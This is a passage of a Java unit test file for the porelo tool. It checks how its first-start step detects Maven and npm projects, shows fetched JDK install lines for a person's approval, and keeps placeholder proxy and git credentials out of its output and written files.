        assertThat(FirstStartAtTerminal.colours(terminal, null)).isTrue();
        assertThat(FirstStartAtTerminal.colours(terminal, "")).as("NO_COLOR, even empty").isFalse();
        assertThat(FirstStartAtTerminal.colours(file, null)).isFalse();
    }

    private static final String PROXY = "http://someone:not-a-real-one@proxy.example:3128";

    private static final String FETCHED =
            "RUN set -eu; mkdir -p /opt/java; curl -fsSL -o /tmp/java.tgz"
                    + " 'https://example.org/temurin/25.0.5/jdk_x64_linux_hotspot_25.0.5_11.tar.gz';"
                    + " echo '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
                    + "  /tmp/java.tgz' | sha256sum -c -; tar xzf /tmp/java.tgz -C /opt/java"
                    + " --strip-components=1; rm /tmp/java.tgz; ln -s /opt/java/bin/* /usr/local/bin/";

    /** What each lookup was given: the plugin, the findings and the proxy settings. */
    private final List<Object> lookedUp = new ArrayList<>();

    /** What the next lookup answers, or throws. */
    private java.util.function.Supplier<java.util.Optional<Resolution>> lookup =
            () ->
                    java.util.Optional.of(
                            new Resolution(
                                    List.of(
                                            tool("run.java", FETCHED, "pom.xml"),
                                            tool("env.JAVA_HOME", "/opt/java", "pom.xml")),
                                    List.of()));

    /** Each plugin answers a finding of its own name, and looks up through {@link #lookup}. */
    private EcosystemDetector lookingUp() {
        return new EcosystemDetector() {
            @Override
            public Detection detect(
                    final org.fuin.porelo.ecosystem.api.InstalledEcosystems.Description plugin,
                    final Path directory,
                    final Path home) {
                detected++;
                return new Detection(
                        new ProjectKind("test", "Test"),
                        List.of(
                                tool("package.maven", "", "pom.xml"),
                                tool("java.version." + plugin.name(), "25", "pom.xml")),
                        List.of(),
                        List.of());
            }

            @Override
            public java.util.Optional<Resolution> resolve(
                    final org.fuin.porelo.ecosystem.api.InstalledEcosystems.Description plugin,
                    final Path directory,
                    final Path home,
                    final List<Finding> findings,
                    final List<Tool> tools,
                    final java.util.Map<String, String> proxies) {
                lookedUp.add(List.of(plugin.name(), findings, proxies));
                return lookup.get();
            }
        };
    }

    private void plugin(final String name) throws Exception {
        final Path plugin =
                org.fuin.porelo.testing.Adapters.file(
                        context.paths().adapterRoots().getFirst(), name);
        Files.writeString(plugin, "#!/bin/sh\nprintf '" + EcosystemFixture.describe(name) + "'\n");
        Files.setPosixFilePermissions(plugin, PosixFilePermissions.fromString("rwx------"));
    }

    @Test
    void aLookupReplacesThatPluginsFindingsWholeAndTheQuestionShowsItsLinesWhole()
            throws Exception {
        plugin();
        detector = lookingUp();

        final FirstStart.Answer plain = firstStart().look(checkout);
        final String withoutLookup = plain.hash();
        final FirstStart.Answer answer =
                firstStart().look(checkout, java.util.Map.of("HTTPS_PROXY", PROXY));
        assertThat(lookedUp)
                .as("the plugin is given its own Detect answer and the proxy settings")
                .containsExactly(
                        List.of(
                                "maven",
                                List.of(
                                        tool("package.maven", "", "pom.xml"),
                                        tool("java.version.maven", "25", "pom.xml")),
                                java.util.Map.of("HTTPS_PROXY", PROXY)));
        assertThat(answer.found())
                .extracting(FirstStart.Found::what, FirstStart.Found::value)
                .as("its answer replaces what Detect found, and every fetched line is whole")
                .containsExactly(
                        org.assertj.core.groups.Tuple.tuple("image line", FETCHED),
                        org.assertj.core.groups.Tuple.tuple("image env", "JAVA_HOME=/opt/java"));
        assertThat(answer.file()).contains(FETCHED, "JAVA_HOME");
        assertThat(answer.hash())
                .as("the fetched lines are part of what a yes names")
                .isNotEqualTo(withoutLookup);
    }

    @Test
    void theQuestionAtATerminalShowsEveryFetchedLineWhole() throws Exception {
        plugin();
        detector = lookingUp();

        assertThat(atTerminal("n")).isNull();

        assertThat(said.toString())
                .as("they run as root of the build, so a person reads them before a yes")
                .contains("  image line  " + FETCHED + "\n")
                .contains("  image env  JAVA_HOME=/opt/java");

        said.getBuffer().setLength(0);
        atTerminal("n", true);
        assertThat(said.toString())
                .contains("found    image line " + FETCHED + " (pom.xml)")
                .contains("found    image env JAVA_HOME=/opt/java");
    }

    @Test
    void aFirstStartSaysWhatItFoundInOneLineAndEverythingWithNotes() throws Exception {
        plugin();
        detector =
                answering(
                        tool("package.maven", "", "pom.xml"),
                        host("repo.example.org", Finding.Origin.YOURS),
                        host("central.example.org", Finding.Origin.YOURS));

        atTerminal("n");

        final java.util.List<String> lines = said.toString().lines().toList();
        assertThat(lines.getFirst())
                .as("what went wrong stands before the question")
                .startsWith("porelo: maven could not look up package.maven");
        assertThat(lines.get(1))
                .startsWith("porelo: this repository has no porelo.yml; found ")
                .contains("package.maven")
                .contains("opens 2 hosts")
                .endsWith("porelo task start --notes)")
                .doesNotContain("pom.xml", "repo.example.org");
        assertThat(lines).noneMatch(line -> line.contains("takes this repository from"));
        assertThat(lines).as("the failure, one line, then what a no says").hasSize(3);

        said.getBuffer().setLength(0);
        atTerminal("n", true);
        assertThat(said.toString())
                .contains("pom.xml", "repo.example.org", "central.example.org")
                .contains("stays in 'default'");
    }

    @Test
    void eachPluginIsGivenItsOwnDetectAnswerAndNoOthers() throws Exception {
        plugin("maven");
        plugin("npm");
        detector = lookingUp();
        lookup = java.util.Optional::empty;

        firstStart().look(checkout, java.util.Map.of());

        assertThat(lookedUp)
                .extracting(each -> (Object) ((List<?>) each).subList(0, 2))
                .containsExactlyInAnyOrder(
                        List.of(
                                "maven",
                                List.of(
                                        tool("package.maven", "", "pom.xml"),
                                        tool("java.version.maven", "25", "pom.xml"))),
                        List.of(
                                "npm",
                                List.of(
                                        tool("package.maven", "", "pom.xml"),
                                        tool("java.version.npm", "25", "pom.xml"))));
    }

    @Test
    void aPluginThatCannotSayOrFailsLeavesWhatDetectFoundAndAFailure() throws Exception {
        plugin();
        detector = lookingUp();

        for (final java.util.function.Supplier<java.util.Optional<Resolution>> answered :
                List.<java.util.function.Supplier<java.util.Optional<Resolution>>>of(
                        java.util.Optional::empty,
                        () -> {
                            throw new org.fuin.porelo.ecosystem.api.EcosystemException(
                                    "maven did not answer within 20 seconds " + PROXY);
                        })) {
            lookup = answered;
            final FirstStart.Answer answer =
                    firstStart().look(checkout, java.util.Map.of("HTTPS_PROXY", PROXY));
            assertThat(answer.outcome()).isEqualTo(FirstStart.Outcome.ASK_NEW);
            assertThat(answer.found())
                    .extracting(FirstStart.Found::what)
                    .as("what Detect found stands, so the question still has a yes")
                    .contains("package.maven", "java.version.maven");
            assertThat(answer.failures())
                    .as("the failure names what was asked")
                    .anyMatch(
                            each ->
                                    each.startsWith(
                                            "maven could not look up package.maven,"
                                                    + " java.version.maven 25: "));
            assertThat(answer.asMap().toString())
                    .as("never the plugin's words, which may repeat its proxy")
                    .doesNotContain("not-a-real-one");
        }
    }

    @Test
    void aReplyThatDoesNotParseSaysNothingOfIt() throws Exception {
        plugin();
        detector = lookingUp();
        // A parser's message may quote the reply, and the reply may repeat the proxy.
        lookup =
                () -> {
                    throw new IllegalArgumentException("duplicate key " + PROXY);
                };

        final FirstStart.Answer answer =
                firstStart().look(checkout, java.util.Map.of("http_proxy", PROXY));
        assertThat(answer.asMap().toString()).doesNotContain("not-a-real-one");
        assertThat(answer.failures()).anyMatch(each -> each.contains("it failed or took longer"));
    }

    @Test
    void aLookupThroughOneProxyIsNotHandedToACallerOfAnother() throws Exception {
        plugin();
        detector = lookingUp();
        final FirstStart asking = firstStart();
        asking.look(checkout, java.util.Map.of("http_proxy", PROXY));
        final int before = lookedUp.size();
        asking.look(checkout, java.util.Map.of());

        assertThat(lookedUp).as("another proxy is another lookup").hasSize(before + 1);
    }

    @Test
    void anAnswerRepeatingAProxySettingIsNotUsed() throws Exception {
        plugin();
        detector = lookingUp();
        lookup =
                () ->
                        java.util.Optional.of(
                                new Resolution(
                                        List.of(
                                                tool(
                                                        "run.java",
                                                        "RUN curl -x " + PROXY,
                                                        "pom.xml")),
                                        List.of()));

        final FirstStart.Answer answer =
                firstStart().look(checkout, java.util.Map.of("http_proxy", PROXY));
        assertThat(answer.asMap().toString())
                .as("a proxy's address may hold a credential")
                .doesNotContain("not-a-real-one");
        assertThat(answer.file()).doesNotContain("not-a-real-one");
        assertThat(answer.failures())
                .anyMatch(each -> each.contains("its answer holds a proxy setting"));
    }

    @Test
    void theYesMeetsTheLookupItsQuestionMadeAndAMissLooksUpAnew() throws Exception {
        plugin();
        detector = lookingUp();
        final FirstStart asking = firstStart();
        final FirstStart.Answer asked = asking.look(checkout, java.util.Map.of());
        // A plugin asked again may answer a newer version than the person read.
        lookup =
                () ->
                        java.util.Optional.of(
                                new Resolution(
                                        List.of(tool("run.java", "RUN echo newer", "pom.xml")),
                                        List.of()));

        assertThatThrownBy(() -> firstStart().confirm(checkout, asked.hash(), java.util.Map.of()))
                .as("another question's yes looks up anew, and meets another text")
                .isInstanceOfSatisfying(
                        FirstStart.Refused.class,
                        refused ->
                                assertThat(refused.reason()).isEqualTo(FirstStart.Reason.MOVED_ON));
        assertThat(lookedUp).hasSize(2);

        assertThat(asking.confirm(checkout, asked.hash(), java.util.Map.of())).isEqualTo("default");
        assertThat(lookedUp).as("the yes took the question's own lookup").hasSize(2);
        assertThat(Files.readString(checkout.resolve("porelo.yml")))
                .as("what the person read is what is written")
                .contains(FETCHED)
                .doesNotContain("newer");
    }

    @Test
    void nobodyToAskLooksNothingUp() throws Exception {
        plugin();
        detector = lookingUp();

        unattended();

        assertThat(detected).isPositive();
        assertThat(lookedUp).isEmpty();
    }

    private static Finding rule(final String key, final String value) {
        return new Finding(
                Finding.Part.RULES, key, value, "settings.xml", 1, Finding.Origin.YOURS, false, "");
    }

    /** A stand-in maven adapter: a settings file naming each repository it is given, or none. */
    private static EcosystemDetector configuring(
            final List<org.fuin.porelo.ecosystem.api.Repository> asked,
            final List<org.fuin.porelo.ecosystem.api.Extension> blocks) {
        return new EcosystemDetector() {
            @Override
            public Detection detect(
                    final org.fuin.porelo.ecosystem.api.InstalledEcosystems.Description plugin,
                    final Path checkout,
                    final Path home) {
                throw new AssertionError("a start detects nothing");
            }

            @Override
            public List<org.fuin.porelo.ecosystem.api.File> configure(
                    final org.fuin.porelo.ecosystem.api.InstalledEcosystems.Description plugin,
                    final List<org.fuin.porelo.ecosystem.api.Repository> repositories,
                    final org.fuin.porelo.ecosystem.api.Extension extension,
                    final org.fuin.porelo.wire.LimitFactors limits) {
                asked.addAll(repositories);
                blocks.add(extension);
                if ("true".equals(extension.values().get("ownSettings"))) {
                    return List.of();
                }
                final StringBuilder mirrors = new StringBuilder();
                repositories.forEach(
                        each ->
                                mirrors.append("<mirror><url>")
                                        .append(each.url())
                                        .append("</url></mirror>"));
                return List.of(
                        new org.fuin.porelo.ecosystem.api.File(
                                ".m2/settings.xml", mirrors.toString(), true));
            }
        };
    }

    /** What the start in 'default' takes from the checkout's own settings, as it is started. */
    private org.fuin.porelo.core.project.Project startedProject() {
        final Path file = new DefaultProject(context).file();
        final var project = ProjectReader.plain().read(file);
        final var found = RepositoryOwnSettings.of(context, file, project.repository("shop"));
        assertThat(found).isNotNull();
        assertThat(found.toAllow(context, "shop")).as("the yes allowed all of it").isEmpty();
        return found.project();
    }

    @Test
    void aRepositoryTheDraftNamesReachesTheStartsToolSettings() throws Exception {
        // The egress host reached the task while the repository did not: the task held no
        // settings file, and the build asked the tool's default hosts.
        plugin();
        detector =
                answering(
                        tool("package.maven", "", "pom.xml"),
                        rule("repository.inhouse", "https://nexus.corp.example/repository/maven/"),
                        rule("credential.inhouse", "inhouse"));

        assertThat(atTerminal("y").project()).isEqualTo("default");

        final List<org.fuin.porelo.ecosystem.api.Repository> asked = new ArrayList<>();
        final ToolSettings.Answer answer =
                ToolSettings.ask(
                        startedProject(),
                        context.paths().adapterRoots(),
                        configuring(asked, new ArrayList<>()),
                        java.util.Map.of());

        assertThat(asked)
                .as("the draft names no credential: the one recorded at its address reads it")
                .containsExactly(
                        new org.fuin.porelo.ecosystem.api.Repository(
                                "inhouse", "https://nexus.corp.example/repository/maven/"));
        assertThat(answer)
                .isInstanceOfSatisfying(
                        ToolSettings.Answer.Files.class,
                        files ->
                                assertThat(files.files())
                                        .singleElement()
                                        .satisfies(
                                                one -> {
                                                    assertThat(one.path())
                                                            .endsWith("/.m2/settings.xml");
                                                    assertThat(one.content())
                                                            .contains(
                                                                    "https://nexus.corp.example/repository/maven/")
                                                            .doesNotContain("password");
                                                }));
    }

    @Test
    void theDraftsBlockForAnAdapterReachesItsConfigure() throws Exception {
        // A person who keeps their own settings file says so in the block, and the adapter
        // then answers no file.
        plugin();
        detector =
                answering(
                        tool("package.maven", "", "pom.xml"),
                        rule("repository.inhouse", "https://nexus.corp.example/repository/maven/"),
                        rule("extension.ownSettings", "true"));

        atTerminal("y");

        final List<org.fuin.porelo.ecosystem.api.Extension> blocks = new ArrayList<>();
        final ToolSettings.Answer answer =
                ToolSettings.ask(
                        startedProject(),
                        context.paths().adapterRoots(),
                        configuring(new ArrayList<>(), blocks),
                        java.util.Map.of());

        assertThat(blocks)
                .singleElement()
                .satisfies(
                        block -> assertThat(block.values()).containsEntry("ownSettings", "true"));
        assertThat(answer).isEqualTo(new ToolSettings.Answer.Files(List.of()));
    }

    @Test
    void aRepositoryWithoutACredentialIsReachedAtItsOwnAddress() throws Exception {
        plugin();
        detector =
                answering(
                        tool("package.maven", "", "pom.xml"),
                        rule("repository.public", "https://repo.example.org/maven/"));

        atTerminal("y");

        final List<org.fuin.porelo.ecosystem.api.Repository> asked = new ArrayList<>();
        ToolSettings.ask(
                startedProject(),
                context.paths().adapterRoots(),
                configuring(asked, new ArrayList<>()),
                java.util.Map.of());

        assertThat(asked)
                .containsExactly(
                        new org.fuin.porelo.ecosystem.api.Repository(
                                "public", "https://repo.example.org/maven/"));
    }

    // Harm: the window's question shows the address, and its yes writes it into the state folder.
    @Test
    void aCheckoutWhoseOriginMayHoldAPasswordIsRefusedWithoutRepeatingIt() throws Exception {
        plugin();
        runner.answering("get-url origin", "https://user:pa/marker-secret@forge.example/shop.git");

        assertThatThrownBy(() -> firstStart().look(checkout))
                .isInstanceOf(FirstStart.Refused.class)
                .hasMessageContaining("git remote set-url origin ADDRESS")
                .hasMessageNotContainingAny("marker-secret", "forge.example");
        assertThat(detected).as("no adapter is asked").isZero();
    }
}
